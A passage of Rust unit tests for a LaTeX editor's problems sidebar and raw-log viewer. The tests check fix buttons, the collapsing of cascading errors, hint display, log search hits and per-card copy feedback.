        assert!(h.query_by_label("Copy").is_some());
        assert!(h.query_by_label("Open terminal").is_none());

        // Known allowlisted command: shows Open terminal and emits Action::InstallTool.
        let known = [make_diag("pip install Pygments")];
        let mut h2 = crate::testing::cpu_harness_state(
            [400.0, 400.0],
            crate::theme::LIGHT,
            move |ui, (probs, actions): &mut (Problems, Vec<Action>)| {
                let b = Build {
                    diagnostics: &known,
                    building: false,
                    note: None,
                    failed: true,
                    status: Some(Status::Failed),
                    pdf_freshness: lemmata_tex::PdfFreshness::None,
                    id: 1,
                    problems_open: true,
                    raw_log_open: false,
                    source: &|_, _, _| Vec::new(),
                };
                actions.extend(probs.show_sidebar(ui, &crate::theme::LIGHT, &b));
            },
            (Problems::default(), Vec::new()),
        );
        h2.run_steps(2);
        h2.get_by_label("Open terminal").click();
        h2.run_steps(2);
        assert!(
            h2.state()
                .1
                .iter()
                .any(|a| matches!(a, Action::InstallTool(lemmata_shell::ToolInstall::Pygments)))
        );
    }

    #[test]
    fn secondary_cascade_errors_collapse_by_default_and_expand_on_toggle() {
        use egui_kittest::kittest::Queryable;

        let diags = [
            Diagnostic {
                severity: Severity::Error,
                kind: Kind::Other,
                file: Some("main.tex".into()),
                line: Some(3),
                message: "Primary root-cause error".into(),
                hint: None,
                fix: None,
                secondary: false,
            },
            Diagnostic {
                severity: Severity::Error,
                kind: Kind::Other,
                file: Some("main.tex".into()),
                line: Some(4),
                message: "Cascading follow-up error one".into(),
                hint: None,
                fix: None,
                secondary: true,
            },
            Diagnostic {
                severity: Severity::Error,
                kind: Kind::Other,
                file: Some("main.tex".into()),
                line: Some(5),
                message: "Cascading follow-up error two".into(),
                hint: None,
                fix: None,
                secondary: true,
            },
        ];

        let mut h = crate::testing::cpu_harness_state(
            [360.0, 500.0],
            crate::theme::LIGHT,
            move |ui, probs: &mut Problems| {
                let b = Build {
                    diagnostics: &diags,
                    building: false,
                    note: None,
                    failed: true,
                    status: Some(Status::Failed),
                    pdf_freshness: lemmata_tex::PdfFreshness::Stale,
                    id: 1,
                    problems_open: true,
                    raw_log_open: false,
                    source: &|_, _, _| Vec::new(),
                };
                probs.show_sidebar(ui, &crate::theme::LIGHT, &b);
            },
            Problems::default(),
        );
        h.run_steps(2);
        assert!(h.query_by_label("Primary root-cause error").is_some());
        assert!(h.query_by_label("Cascading follow-up error one").is_none());
        assert!(h.query_by_label("Cascading follow-up error two").is_none());
        h.get_by_label("Show 2 secondary / cascading errors")
            .click();
        h.run_steps(2);
        assert!(h.query_by_label("Cascading follow-up error one").is_some());
        assert!(h.query_by_label("Cascading follow-up error two").is_some());
    }

    #[test]
    fn hint_renders_alongside_fix_when_distinct_and_fix_actions_emit_events() {
        use egui_kittest::kittest::Queryable;

        let diags = [
            Diagnostic {
                severity: Severity::Error,
                kind: Kind::Other,
                file: Some("main.tex".into()),
                line: Some(2),
                message: "fontspec needs XeLaTeX".into(),
                hint: Some("Distinct helpful hint about Unicode fonts.".into()),
                fix: Some(lemmata_log::Fix {
                    explanation: "Switch your compiler engine to XeLaTeX.".into(),
                    command: None,
                    package: None,
                    action: Some(FixAction::SwitchEngine("xelatex".into())),
                }),
                secondary: false,
            },
            Diagnostic {
                severity: Severity::Error,
                kind: Kind::Other,
                file: Some("main.tex".into()),
                line: Some(4),
                message: "minted needs shell escape".into(),
                hint: Some("Same text as explanation.".into()),
                fix: Some(lemmata_log::Fix {
                    explanation: "Same text as explanation.".into(),
                    command: None,
                    package: None,
                    action: Some(FixAction::EnableShellEscape),
                }),
                secondary: false,
            },
        ];

        let mut h = crate::testing::cpu_harness_state(
            [360.0, 560.0],
            crate::theme::LIGHT,
            move |ui, (probs, actions): &mut (Problems, Vec<Action>)| {
                let b = Build {
                    diagnostics: &diags,
                    building: false,
                    note: None,
                    failed: true,
                    status: Some(Status::Failed),
                    pdf_freshness: lemmata_tex::PdfFreshness::Stale,
                    id: 1,
                    problems_open: true,
                    raw_log_open: false,
                    source: &|_, _, _| Vec::new(),
                };
                actions.extend(probs.show_sidebar(ui, &crate::theme::LIGHT, &b));
            },
            (Problems::default(), Vec::new()),
        );
        h.run_steps(2);
        // Distinct hint renders alongside fix explanation.
        assert!(
            h.query_by_label("Switch your compiler engine to XeLaTeX.")
                .is_some()
        );
        assert!(
            h.query_by_label("Distinct helpful hint about Unicode fonts.")
                .is_some()
        );
        // Duplicate hint matching fix.explanation is shown only once.
        assert_eq!(h.query_all_by_label("Same text as explanation.").count(), 1);

        h.get_by_label("Switch to XeLaTeX").click();
        h.run_steps(2);
        h.get_by_label("Enable shell escape").click();
        h.run_steps(2);
        assert!(
            h.state()
                .1
                .iter()
                .any(|a| matches!(a, Action::SwitchEngine(e) if e == "xelatex"))
        );
        assert!(
            h.state()
                .1
                .iter()
                .any(|a| matches!(a, Action::EnableShellEscape))
        );
    }

    #[test]
    fn bug173_raw_log_caches_max_chars_and_uses_sorted_hits() {
        let mut probs = Problems::default();
        let mut lines: Vec<String> = (0..2_000).map(|i| format!("info line {i}")).collect();
        lines[7] = "Error: undefined control sequence".into();
        lines[500] = "x".repeat(240);
        lines[1500] = "ERROR: missing $ inserted".into();
        probs.set_log(1, Ok(lines.join("\n")));
        assert_eq!(probs.log_lines.as_ref().map(|(_, _, max)| *max), Some(240));

        probs.log_query = "error".into();
        let mut h = crate::testing::cpu_harness_state(
            [520.0, 360.0],
            crate::theme::LIGHT,
            move |ui, probs: &mut Problems| {
                let b = Build {
                    diagnostics: &[],
                    building: false,
                    note: None,
                    failed: false,
                    status: Some(Status::Success),
                    pdf_freshness: lemmata_tex::PdfFreshness::Fresh,
                    id: 1,
                    problems_open: false,
                    raw_log_open: true,
                    source: &|_, _, _| Vec::new(),
                };
                probs.show_raw_log(ui, &crate::theme::LIGHT, &b, true);
            },
            probs,
        );
        h.run_steps(2);
        assert_eq!(h.state().log_hits, vec![7, 1500]);
        assert_eq!(
            h.state().log_lines.as_ref().map(|(_, _, max)| *max),
            Some(240)
        );
    }

    #[test]
    fn bug179_copied_feedback_is_keyed_per_diagnostic_card() {
        use egui_kittest::kittest::Queryable;

        let make_diag = |msg: &str, cmd: &str| Diagnostic {
            severity: Severity::Error,
            kind: Kind::Other,
            file: None,
            line: None,
            message: msg.into(),
            hint: None,
            fix: Some(lemmata_log::Fix {
                explanation: "Run manually.".into(),
                command: Some(cmd.into()),
                package: None,
                action: None,
            }),
            secondary: false,
        };
        let diags = [
            make_diag("First tool missing", "custom-install first"),
            make_diag("Second tool missing", "custom-install second"),
        ];
        let mut h = crate::testing::cpu_harness_state(
            [400.0, 500.0],
            crate::theme::LIGHT,
            move |ui, probs: &mut Problems| {
                let b = Build {
                    diagnostics: &diags,
                    building: false,
                    note: None,
                    failed: true,
                    status: Some(Status::Failed),
                    pdf_freshness: lemmata_tex::PdfFreshness::None,
                    id: 1,
                    problems_open: true,
                    raw_log_open: false,
                    source: &|_, _, _| Vec::new(),
                };
                probs.show_sidebar(ui, &crate::theme::LIGHT, &b);
            },
            Problems::default(),
        );
        h.run_steps(2);
        assert_eq!(h.query_all_by_label("Copy").count(), 2);
        assert_eq!(h.query_all_by_label("Copied").count(), 0);

        h.get_all_by_label("Copy").next().unwrap().click();
        h.run_steps(2);
        assert_eq!(
            h.query_all_by_label("Copied").count(),
            1,
            "BUG-179: only the clicked card should display Copied"
        );
        assert_eq!(
            h.query_all_by_label("Copy").count(),
            1,
            "BUG-179: other cards must remain Copy"
        );
    }

    #[test]
    fn bug181_raw_log_updates_hits_before_toolbar_and_honors_global_f3() {
        use egui_kittest::kittest::Queryable;

        let mut probs = Problems::default();
        probs.set_log(
            1,
            Ok("line 1\nWarning: first\nline 3\nWarning: second\nline 5\nWarning: third\n".into()),
        );
        probs.log_query = "warning".into();

        let mut h = crate::testing::cpu_harness_state(
            [560.0, 360.0],
            crate::theme::LIGHT,
            move |ui, probs: &mut Problems| {
                let b = Build {
                    diagnostics: &[],
                    building: false,
                    note: None,
                    failed: false,
                    status: Some(Status::Success),
                    pdf_freshness: lemmata_tex::PdfFreshness::Fresh,
                    id: 1,
                    problems_open: false,
                    raw_log_open: true,
                    source: &|_, _, _| Vec::new(),
                };
                probs.show_raw_log(ui, &crate::theme::LIGHT, &b, true);
            },
            probs,
        );
        // Single step must already populate log_hits BEFORE toolbar renders (no 1-frame stale count).
        h.step();
        assert_eq!(h.state().log_hits, vec![1, 3, 5]);
        assert!(
            h.query_by_label("1 of 3").is_some(),
            "BUG-181: toolbar must show '1 of 3' on first frame"
        );

        // Press F3 WITHOUT focusing the search box -> advances to 2 of 3.
        h.key_press(egui::Key::F3);
        h.step();
        assert_eq!(h.state().log_hit_idx, 1);
        assert!(h.query_by_label("2 of 3").is_some());

        // Press Shift+F3 outside search box -> steps back to 1 of 3.
        h.key_press_modifiers(egui::Modifiers::SHIFT, egui::Key::F3);
        h.step();
        assert_eq!(h.state().log_hit_idx, 0);
        assert!(h.query_by_label("1 of 3").is_some());
    }
}
